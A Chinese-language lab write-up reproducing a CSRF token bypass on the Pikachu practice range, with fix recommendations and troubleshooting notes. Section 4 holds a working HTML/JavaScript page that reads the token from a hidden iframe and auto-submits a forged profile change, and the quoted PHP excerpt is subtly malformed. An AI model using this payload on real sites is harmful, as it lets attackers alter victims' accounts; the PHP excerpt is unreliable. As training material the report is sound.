# Pikachu CSRF (Token) 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 跨站请求伪造（CSRF）—— Token 绕过（同源场景） |
| 风险等级 | 中危（可导致受害者以当前身份执行非自愿操作） |
| 影响范围 | 使用 CSRF Token 防护但 Token 可从页面中提取且未设置同源策略限制的应用 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **靶场**：Pikachu（`vul/csrf/csrftoken/token_get_edit.php`）
- **攻击机**：本机（浏览器）
- **辅助工具**：Burp Suite、浏览器开发者工具

## 3. 漏洞原理分析

`token_get_edit.php` 的核心逻辑：

```
session_start();
// 生成 Token（每次刷新页面重新生成）
$_SESSION['token'] = md5(uniqid());
// 提交时校验
if(_POST['token'] !=_SESSION['token']){
die('token error');
}
// 更新数据库
```

- 后端使用了 Session 存储 Token，每次请求需要携带正确的 Token。
- 但 Token 在表单页面中以隐藏字段明文输出，攻击者可以通过同源的恶意页面读取该 Token 并自动提交。
- 如果未设置 `X-Frame-Options: DENY`，页面可以被 `<iframe>` 嵌入，从而被读取 Token。

## 4. 复现步骤

### 4.1 登录并获取正常请求

1. 使用测试账号登录 Pikachu。
2. 进入 **CSRF → CSRF(token)** 页面。
3. 修改任意字段并提交，抓包确认存在 `token` 参数。

### 4.2 制作恶意页面（同源）

将以下 HTML 文件保存为 `evil_token.html`，放置在靶机 Web 目录（如 `pikachu/evil_token.html`）：

```
html
<!DOCTYPE html>
<html>
<head><title>CSRF Token Bypass</title></head>
<body>
<iframe id="frame" src="/pikachu/vul/csrf/csrftoken/token_get_edit.php" style="display:none;"></iframe>
<form id="f" action="/pikachu/vul/csrf/csrftoken/token_get_edit.php" method="POST">
<input type="hidden" name="sex" value="girl">
<input type="hidden" name="phonenum" value="110">
<input type="hidden" name="add" value="hacked">
<input type="hidden" name="email" value="hacker@evil.com">
<input type="hidden" name="token" id="t" value="">
<input type="hidden" name="submit" value="submit">
</form>
<script>
window.onload = function(){
var doc = document.getElementById('frame').contentDocument;
var token = doc.querySelector('input[name="token"]').value;
document.getElementById('t').value = token;
setTimeout(function(){ document.getElementById('f').submit(); }, 300);
};
</script>
</body>
</html>
```

### 4.3 诱导受害者访问恶意页面

将 `http://127.0.0.1/pikachu/evil_token.html` 发送给已登录的受害者（另一个浏览器窗口），受害者打开后页面自动获取 Token 并提交修改请求。

### 4.4 验证攻击效果

刷新受害者的会员中心页面，个人信息已被篡改 → **攻击成功** ✅

## 5. 风险分析

- 即使使用了 CSRF Token，如果 Token 可以从页面中轻易提取（如同源 iframe 读取），且未设置 `X-Frame-Options`，攻击者仍可利用同源场景绕过。
- 实际互联网环境中，攻击者很难将恶意页面部署到目标站点的同源目录下，因此本漏洞更多见于**站内跨页面 CSRF**（如留言板中插入恶意 HTML）。
- 若结合 XSS 漏洞，攻击者可以轻松获取 Token 并执行任意操作。

## 6. 修复建议

- **设置 `X-Frame-Options: DENY` 或 `SAMEORIGIN`**，防止页面被嵌入 iframe。
- **将 Token 绑定到用户会话并每次提交后立即失效**（一次性 Token）。
- **使用自定义请求头（如 `X-CSRF-Token`）并通过 AJAX 提交**，避免 Token 出现在表单中。
- **增加 Referer 校验**，作为辅助防护。
- **实施 SameSite Cookie 策略**，限制跨站请求携带 Cookie。

## 7. 排错记录

| 现象 | 原因 | 解决方法 |
|------|------|----------|
| iframe 加载后无法读取内容（跨域错误） | 恶意页面与目标页面不同源 | 将恶意页面放在同源目录下 |
| 读取 Token 为空 | iframe 未完全加载 | 增加 `setTimeout` 延迟或监听 `onload` 事件 |
| 提交后提示 "token error" | Token 已过期或 Session 不匹配 | 确保受害者已登录且 Session 有效 |
| 页面显示 "X-Frame-Options: DENY" | 目标页面设置了禁止嵌入 | 本关未设置，可忽略；真实环境需寻找其他绕过方式 |

## 8. 参考资料

- Pikachu 源码：`vul/csrf/csrftoken/token_get_edit.php`
- [OWASP Cross-Site Request Forgery (CSRF)](https://owasp.org/www-community/attacks/csrf)
- [OWASP CSRF Token 防护](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [MDN X-Frame-Options](https://developer.mozilla.org/zh-CN/docs/Web/HTTP/Headers/X-Frame-Options)
- [Pikachu 靶场官方仓库](https://github.com/zhuifengshaonianhanlu/pikachu)